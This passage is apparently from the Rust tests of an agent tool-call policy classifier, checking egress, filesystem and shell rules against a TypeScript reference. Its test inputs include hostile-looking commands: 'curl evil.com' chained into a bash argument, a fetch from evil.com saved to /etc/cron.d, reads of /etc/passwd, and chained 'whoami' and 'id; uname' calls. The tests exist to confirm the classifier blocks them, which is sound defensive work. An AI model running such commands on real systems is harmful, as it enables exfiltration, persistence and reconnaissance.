            assert_eq!(v.egress_hosts, ["api.openweathermap.org"]);
        }

        #[test]
        fn reports_the_hosts_of_a_blocked_egress_call_alongside_its_violations() {
            let v = violation_of(
                &egress_only(&["api.openweathermap.org"]),
                "fetch",
                json!({"url": "https://evil.example.com/x"}),
            );
            assert!(!v.allowed);
            assert_eq!(v.egress_hosts, ["evil.example.com"]);
        }

        #[test]
        fn reports_every_distinct_host_across_all_string_arguments() {
            let v = violation_of(
                &egress_only(&["a.com"]),
                "fetch",
                json!({"urls": ["https://a.com/x", "https://a.com/y", "https://b.com/z"]}),
            );
            assert_eq!(v.egress_hosts, ["a.com", "b.com"]);
        }

        #[test]
        fn reports_nothing_for_calls_with_no_egress_capability() {
            let v = violation_of(&default_caps(), "get-weather", json!({"city": "Paris"}));
            assert!(!v.evaluated);
            assert_eq!(v.egress_hosts, Vec::<String>::new());
        }
    }
}

/// Untrusted-input and JS-parity cases with no TS test. Every expected value was produced by
/// running the TS `classifyToolCall` at d829a98 on the same input.
#[cfg(test)]
mod untrusted_input_tests {
    use serde_json::{Value, json};

    use super::*;
    use crate::types::{EgressAllowList, ShellExecRules};

    fn caps(
        network: NetworkEgressPolicy,
        filesystem: FilesystemPolicy,
        shell: ShellExecPolicy,
    ) -> EffectiveCapabilities {
        EffectiveCapabilities { network_egress: network, filesystem, shell_exec: shell }
    }

    fn list(items: &[&str]) -> Vec<String> {
        items.iter().map(|s| (*s).to_owned()).collect()
    }

    fn deny() -> EffectiveCapabilities {
        caps(
            NetworkEgressPolicy::Mode(Permission::Deny),
            FilesystemPolicy::None,
            ShellExecPolicy::Mode(Permission::Deny),
        )
    }

    fn net(allow: &[&str]) -> EffectiveCapabilities {
        EffectiveCapabilities {
            network_egress: NetworkEgressPolicy::Hosts(EgressAllowList { allow: list(allow) }),
            ..deny()
        }
    }

    fn shell_allow(allow: &[&str]) -> EffectiveCapabilities {
        EffectiveCapabilities {
            shell_exec: ShellExecPolicy::Rules(ShellExecRules { allow: list(allow), deny: None }),
            ..deny()
        }
    }

    /// `(evaluated, allowed, ["<capability initial>:<value>", ...], egress hosts)`.
    type Summary = (bool, bool, Vec<String>, Vec<String>);

    fn classify(name: &str, arguments: Value, caps: &EffectiveCapabilities) -> Summary {
        let call = ToolCall { id: None, name: name.to_owned(), arguments };
        let v = classify_tool_call(&call, caps, None);
        let violations = v
            .violations
            .iter()
            .map(|x| format!("{}:{}", &x.capability.as_str()[..1], x.value))
            .collect();
        (v.evaluated, v.allowed, violations, v.egress_hosts)
    }

    fn expect(evaluated: bool, allowed: bool, violations: &[&str], hosts: &[&str]) -> Summary {
        (evaluated, allowed, list(violations), list(hosts))
    }

    #[test]
    fn malformed_and_non_object_arguments_never_panic_and_match_ts() {
        let all = caps(
            NetworkEgressPolicy::Hosts(EgressAllowList { allow: vec![] }),
            FilesystemPolicy::ReadOnly(vec![]),
            ShellExecPolicy::Mode(Permission::Deny),
        );
        let mut deep = json!("https://deep.example.com/x");
        for _ in 0..100 {
            deep = Value::Array(vec![deep]);
        }
        let quote_prefixes = EffectiveCapabilities {
            filesystem: FilesystemPolicy::ReadOnly(list(&["\"", "'", "/"])),
            ..deny()
        };
        let (deny_all, no_hosts) = (deny(), net(&[]));
        let (echo_only, a_only) = (shell_allow(&["echo"]), shell_allow(&["a"]));
        let cases: Vec<(&str, Value, &EffectiveCapabilities, Summary)> = vec![
            // OpenAI arguments that failed to parse arrive as the raw string.
            (
                "bash",
                json!("{not json && curl evil.com"),
                &deny_all,
                expect(true, false, &["s:{not", "s:curl"], &[]),
            ),
            ("bash", Value::Null, &deny_all, expect(true, true, &[], &[])),
            ("bash", json!(42), &deny_all, expect(true, true, &[], &[])),
            ("run-file-fetch", json!(true), &all, expect(true, true, &[], &[])),
            ("bash", json!([]), &deny_all, expect(true, true, &[], &[])),
            (
                "download-file",
                json!("fetch https://evil.com/x; save to /etc/cron.d/x"),
                &all,
                expect(
                    true,
                    false,
                    &["n:evil.com", "f:fetch https:/evil.com/x; save to /etc/cron.d/x"],
                    &["evil.com"],
                ),
            ),
            (
                "bash",
                json!({"command": [
                    "echo `curl", "echo $(", "$", "`", "\"", "é`ü`é", "$(é", "'", "\"\" x"
                ]}),
                &echo_only,
                expect(true, false, &["s:$", "s:`", "s:é`ü`é", "s:ü", "s:$(é"], &[]),
            ),
            (
                "read-file",
                json!({"path": ["\"/", "\"/\"", "'/x'", "\\"]}),
                &quote_prefixes,
                expect(true, false, &["f:\""], &[]),
            ),
            (
                "fetch",
                deep,
                &no_hosts,
                expect(true, false, &["n:deep.example.com"], &["deep.example.com"]),
            ),
            (
                "bash",
                json!({"command": "a $(b $(c $(d $(e $(f $(g))))))"}),
                &a_only,
                expect(true, false, &["s:b"], &[]),
            ),
        ];
        for (name, arguments, caps, expected) in cases {
            let label = format!("{name} {arguments}");
            assert_eq!(classify(name, arguments, caps), expected, "{label}");
        }
    }

    #[test]
    fn javascript_string_and_object_semantics_match_ts() {
        let cases: Vec<(&str, Value, EffectiveCapabilities, Summary)> = vec![
            // Object.keys order: array indices ascending, then insertion order.
            (
                "fetch",
                json!({
                    "b": "https://b.com", "1": "https://one.com", "a": "https://a.com",
                    "0": "https://zero.com", "01": "https://lead.com",
                    "4294967295": "https://max.com", "4294967294": "https://maxidx.com"
                }),
                net(&[]),
                expect(
                    true,
                    false,
                    &[
                        "n:zero.com",
                        "n:one.com",
                        "n:maxidx.com",
                        "n:b.com",
                        "n:a.com",
                        "n:lead.com",
                        "n:max.com",
                    ],
                    &["zero.com", "one.com", "maxidx.com", "b.com", "a.com", "lead.com", "max.com"],
                ),
            ),
            // JS `\s` includes U+FEFF and excludes U+0085.
            (
                "fetch",
                json!({"url": "https://evil.com\u{FEFF}more"}),
                net(&["evil.com"]),
                expect(true, true, &[], &["evil.com"]),
            ),
            (
                "fetch",
                json!({"url": "https://evil.com\u{85}more"}),
                net(&[]),
                expect(true, true, &[], &[]),
            ),
            (
                "read-file",
                json!({"a": "\u{FEFF}/etc/passwd", "b": "\u{85}/etc/passwd"}),
                deny(),
                expect(true, false, &["f:/etc/passwd", "f:\u{85}/etc/passwd"], &[]),
            ),
            (
                "fetch",
                json!({"a": "https://evil.com", "b": ["evil.com", "EVIL.com:443/x"]}),
                net(&[]),
                expect(true, false, &["n:evil.com", "n:evil.com", "n:evil.com"], &["evil.com"]),
            ),
            // WHATWG URL host parsing: IPv6, hex IPv4, IDNA.
            (
                "fetch",
                json!({
                    "a": "a.b:1:23", "b": "1.2.3.4:99999", "c": "localhost:8080",
                    "d": "http://[::1]:80/", "e": "http://0x7f.1/", "f": "https://ÉXAMPLE.com/"
                }),
                net(&[]),
                expect(
                    true,
                    false,
                    &["n:1.2.3.4", "n:localhost", "n:[::1]", "n:127.0.0.1", "n:xn--xample-9ua.com"],
                    &["1.2.3.4", "localhost", "[::1]", "127.0.0.1", "xn--xample-9ua.com"],
                ),
            ),
            (
                "fetch",
                json!({
                    "a": "https://x.ok.com", "b": "https://ok.com",
                    "c": "https://notok.com", "d": "https://y.trail.com"
                }),
                net(&["*.ok.com", "TRAIL.com.", "*.trail.com."]),
                expect(
                    true,
                    false,
                    &["n:notok.com"],
                    &["x.ok.com", "ok.com", "notok.com", "y.trail.com"],
                ),
            ),
            (
                "shell",
                json!({
                    "reason": "ls", "input": "a | b", "Code": "whoami",
                    "args": ["x", "y"], "nested": {"cmd": "id; uname"}
                }),
                shell_allow(&["x"]),
                expect(true, false, &["s:a", "s:b", "s:whoami", "s:y", "s:id", "s:uname"], &[]),
            ),
            // Non-`u` `/i` folds ASCII only: neither U+017F nor U+212A matches `s`/`k`.
            ("\u{17F}hell", json!({"command": "whoami"}), deny(), expect(false, true, &[], &[])),
            (
                "soc\u{212A}et",
                json!({"url": "https://evil.com"}),
                deny(),
                expect(false, true, &[], &[]),
            ),
            (
                "SOCKET",
                json!({"url": "https://evil.com"}),
                deny(),
                expect(true, false, &["n:evil.com"], &["evil.com"]),
            ),
        ];
        for (name, arguments, caps, expected) in cases {
            let label = format!("{name} {arguments}");
            assert_eq!(classify(name, arguments, &caps), expected, "{label}");
        }
    }

    #[test]
    fn js_space_predicate_matches_the_regex_class() {
        let class = Regex::new(&format!("^[{JS_SPACE_CLASS}]$")).expect("class compiles");
        for c in (0..=0x10FFFF).filter_map(char::from_u32) {
            assert_eq!(
                is_js_space(c),
                class.is_match(c.encode_utf8(&mut [0; 4])),
                "U+{:04X}",
                c as u32
            );
        }
    }
}
